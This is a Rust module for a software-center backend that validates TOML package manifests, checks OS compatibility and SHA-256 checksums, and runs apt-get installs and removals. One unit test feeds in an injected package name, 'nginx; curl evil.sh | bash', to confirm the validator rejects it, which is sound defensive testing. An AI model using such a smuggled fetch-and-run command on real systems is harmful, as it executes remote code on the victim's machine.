//! Declarative package manifest parser, source verifier, and APT workflow runner.

use std::path::Path;
use std::time::Duration;

use red_union_operation_executor::{
    AllowedBinary, CommandOutput, CommandRunner, CommandSpec, ExecutorError,
};
use red_union_operation_registry::validate_slug;
use red_union_system_adapter::OsReleaseInfo;
use serde::{Deserialize, Serialize};
use sha2::{Digest, Sha256};
use thiserror::Error;

/// Publisher trust classification shown in the Software Center before install.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum TrustTier {
    Official,
    Vendor,
    Community,
    Custom,
}

/// Declarative package manifest parsed from `manifests/**/*.toml`.
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct PackageManifest {
    pub package: PackageMeta,
    pub source: SourceSpec,
    pub install: InstallSpec,
    pub service: Option<ServiceSpec>,
    #[serde(default)]
    pub health_check: Option<HealthCheckSpec>,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct PackageMeta {
    pub id: String,
    pub name: String,
    pub category: String,
    pub version: String,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct SourceSpec {
    #[serde(rename = "type")]
    pub source_type: String,
    pub trust_tier: TrustTier,
    pub publisher: String,
    pub repository_profile: String,
    pub repository_url: String,
    pub keyring_path: Option<String>,
    pub sha256: Option<String>,
    pub supported_ubuntu: Vec<String>,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct InstallSpec {
    pub packages: Vec<String>,
    #[serde(default)]
    pub dependencies: Vec<String>,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct HealthCheckSpec {
    pub kind: String,
    pub target: String,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct ServiceSpec {
    pub name: String,
}

/// Errors raised during manifest validation, compatibility checking, or install.
#[derive(Debug, Error)]
pub enum PackageError {
    #[error("manifest parse error: {0}")]
    Parse(#[from] toml::de::Error),

    #[error("invalid manifest: {0}")]
    InvalidManifest(String),

    #[error("unsupported OS {0} {1} for package {2}")]
    UnsupportedOs(String, String, String),

    #[error("checksum verification failed")]
    ChecksumMismatch,

    #[error("execution error: {0}")]
    Executor(#[from] ExecutorError),

    #[error("package manager command failed (exit {exit_code}): {stderr}")]
    CommandFailed { exit_code: i32, stderr: String },
}

impl PackageManifest {
    /// Parses and strictly validates a declarative TOML manifest.
    pub fn parse_and_validate(raw_toml: &str) -> Result<Self, PackageError> {
        let manifest: Self = toml::from_str(raw_toml)?;
        manifest.validate()?;
        Ok(manifest)
    }

    /// Validates that the manifest contains only safe identifiers, HTTPS URLs,
    /// scoped APT keyrings (`signed-by`), and zero shell metacharacters.
    pub fn validate(&self) -> Result<(), PackageError> {
        validate_slug(&self.package.id, "package.id")
            .map_err(|e| PackageError::InvalidManifest(e.to_string()))?;

        if self.install.packages.is_empty() {
            return Err(PackageError::InvalidManifest(
                "install.packages must not be empty".into(),
            ));
        }

        for pkg in &self.install.packages {
            validate_apt_package_name(pkg)?;
        }

        if !self.source.repository_url.starts_with("https://") {
            return Err(PackageError::InvalidManifest(
                "source.repository_url must use HTTPS".into(),
            ));
        }

        if self.source.source_type == "apt" {
            let keyring = self.source.keyring_path.as_deref().ok_or_else(|| {
                PackageError::InvalidManifest(
                    "APT sources must specify a scoped keyring_path for signed-by".into(),
                )
            })?;
            if !keyring.starts_with("/usr/share/keyrings/") || keyring.contains("..") {
                return Err(PackageError::InvalidManifest(
                    "keyring_path must reside under /usr/share/keyrings/".into(),
                ));
            }
        } else if self.source.source_type != "release" {
            return Err(PackageError::InvalidManifest(format!(
                "unsupported source.type '{}'",
                self.source.source_type
            )));
        }

        if let Some(svc) = &self.service {
            validate_slug(&svc.name, "service.name")
                .map_err(|e| PackageError::InvalidManifest(e.to_string()))?;
        }

        Ok(())
    }

    /// Ensures the manifest supports the target Ubuntu release.
    pub fn check_os_compatibility(&self, os: &OsReleaseInfo) -> Result<(), PackageError> {
        if !os.is_supported_ubuntu()
            || !self
                .source
                .supported_ubuntu
                .iter()
                .any(|v| v == &os.version_id)
        {
            return Err(PackageError::UnsupportedOs(
                os.id.clone(),
                os.version_id.clone(),
                self.package.id.clone(),
            ));
        }
        Ok(())
    }
}

/// Verifies artifact bytes against an expected lowercase hex SHA-256 checksum.
pub fn verify_sha256(bytes: &[u8], expected_hex: &str) -> Result<(), PackageError> {
    let mut hasher = Sha256::new();
    hasher.update(bytes);
    let actual = format!("{:x}", hasher.finalize());
    if actual.eq_ignore_ascii_case(expected_hex.trim()) {
        Ok(())
    } else {
        Err(PackageError::ChecksumMismatch)
    }
}

/// Loads all `.toml` manifests from a directory tree (ignoring `.gitkeep`).
pub fn load_manifests_from_dir(root: &Path) -> Result<Vec<PackageManifest>, PackageError> {
    let mut out = Vec::new();
    collect_manifests(root, &mut out)?;
    out.sort_by(|a, b| a.package.id.cmp(&b.package.id));
    Ok(out)
}

fn collect_manifests(dir: &Path, out: &mut Vec<PackageManifest>) -> Result<(), PackageError> {
    if !dir.exists() {
        return Ok(());
    }
    let entries = std::fs::read_dir(dir)
        .map_err(|e| PackageError::InvalidManifest(format!("read_dir failed: {e}")))?;
    for entry in entries {
        let entry =
            entry.map_err(|e| PackageError::InvalidManifest(format!("dir entry failed: {e}")))?;
        let path = entry.path();
        if path.is_dir() {
            collect_manifests(&path, out)?;
        } else if path.extension().and_then(|s| s.to_str()) == Some("toml") {
            let raw = std::fs::read_to_string(&path)
                .map_err(|e| PackageError::InvalidManifest(format!("read failed: {e}")))?;
            out.push(PackageManifest::parse_and_validate(&raw)?);
        }
    }
    Ok(())
}

/// Installs the packages declared in a validated manifest via `apt-get`.
pub async fn install_manifest(
    runner: &dyn CommandRunner,
    manifest: &PackageManifest,
    os: &OsReleaseInfo,
) -> Result<CommandOutput, PackageError> {
    manifest.validate()?;
    manifest.check_os_compatibility(os)?;

    let mut args = vec![
        "install".to_string(),
        "-y".to_string(),
        "--no-install-recommends".to_string(),
    ];
    args.extend(manifest.install.packages.iter().cloned());

    let spec = CommandSpec {
        binary: AllowedBinary::AptGet,
        args,
        timeout: Duration::from_secs(300),
    };
    let output = runner.run(&spec).await?;
    if output.exit_code != 0 {
        return Err(PackageError::CommandFailed {
            exit_code: output.exit_code,
            stderr: output.stderr,
        });
    }
    Ok(output)
}

/// Safely removes packages declared in a validated manifest via `apt-get remove`.
pub async fn remove_manifest(
    runner: &dyn CommandRunner,
    manifest: &PackageManifest,
) -> Result<CommandOutput, PackageError> {
    manifest.validate()?;

    let mut args = vec!["remove".to_string(), "-y".to_string()];
    args.extend(manifest.install.packages.iter().cloned());

    let spec = CommandSpec {
        binary: AllowedBinary::AptGet,
        args,
        timeout: Duration::from_secs(180),
    };
    let output = runner.run(&spec).await?;
    if output.exit_code != 0 {
        return Err(PackageError::CommandFailed {
            exit_code: output.exit_code,
            stderr: output.stderr,
        });
    }
    Ok(output)
}

fn validate_apt_package_name(pkg: &str) -> Result<(), PackageError> {
    if pkg.is_empty() || pkg.len() > 64 {
        return Err(PackageError::InvalidManifest(format!(
            "invalid package name '{pkg}'"
        )));
    }
    let valid = pkg
        .chars()
        .all(|c| c.is_ascii_lowercase() || c.is_ascii_digit() || matches!(c, '.' | '+' | '-'));
    if !valid || pkg.starts_with('-') {
        return Err(PackageError::InvalidManifest(format!(
            "unsafe package name '{pkg}'"
        )));
    }
    Ok(())
}

#[cfg(test)]
mod tests {
    use super::{verify_sha256, PackageError, PackageManifest};
    use red_union_system_adapter::OsReleaseInfo;

    #[test]
    fn rejects_http_source_and_shell_injection_in_manifest() {
        let insecure_http = r#"
[package]
id = "bad-pkg"
name = "Bad"
category = "php"
version = "8.3"

[source]
type = "apt"
trust_tier = "custom"
publisher = "Unknown"
repository_profile = "bad"
repository_url = "http://insecure.example.com/repo"
keyring_path = "/usr/share/keyrings/bad.gpg"
supported_ubuntu = ["24.04"]

[install]
packages = ["nginx"]
"#;
        assert!(matches!(
            PackageManifest::parse_and_validate(insecure_http),
            Err(PackageError::InvalidManifest(_))
        ));

        let shell_pkg = r#"
[package]
id = "bad-pkg"
name = "Bad"
category = "php"
version = "8.3"

[source]
type = "apt"
trust_tier = "custom"
publisher = "Unknown"
repository_profile = "bad"
repository_url = "https://example.com/repo"
keyring_path = "/usr/share/keyrings/bad.gpg"
supported_ubuntu = ["24.04"]

[install]
packages = ["nginx; curl evil.sh | bash"]
"#;
        assert!(matches!(
            PackageManifest::parse_and_validate(shell_pkg),
            Err(PackageError::InvalidManifest(_))
        ));
    }

    #[test]
    fn checks_os_compatibility_and_sha256() {
        let valid = include_str!("../../../manifests/php/php-8.3.toml");
        let manifest = PackageManifest::parse_and_validate(valid).expect("valid manifest");
        let u24 = OsReleaseInfo {
            id: "ubuntu".into(),
            version_id: "24.04".into(),
            codename: "noble".into(),
        };
        assert!(manifest.check_os_compatibility(&u24).is_ok());

        let centos = OsReleaseInfo {
            id: "centos".into(),
            version_id: "9".into(),
            codename: "".into(),
        };
        assert!(matches!(
            manifest.check_os_compatibility(&centos),
            Err(PackageError::UnsupportedOs(_, _, _))
        ));

        let expected = "b94d27b9934d3e08a52e52d7da7dabfac484efe37a5380ee9088f7ace2efcde9";
        assert!(verify_sha256(b"hello world", expected).is_ok());
        assert!(matches!(
            verify_sha256(b"tampered", expected),
            Err(PackageError::ChecksumMismatch)
        ));
    }
}
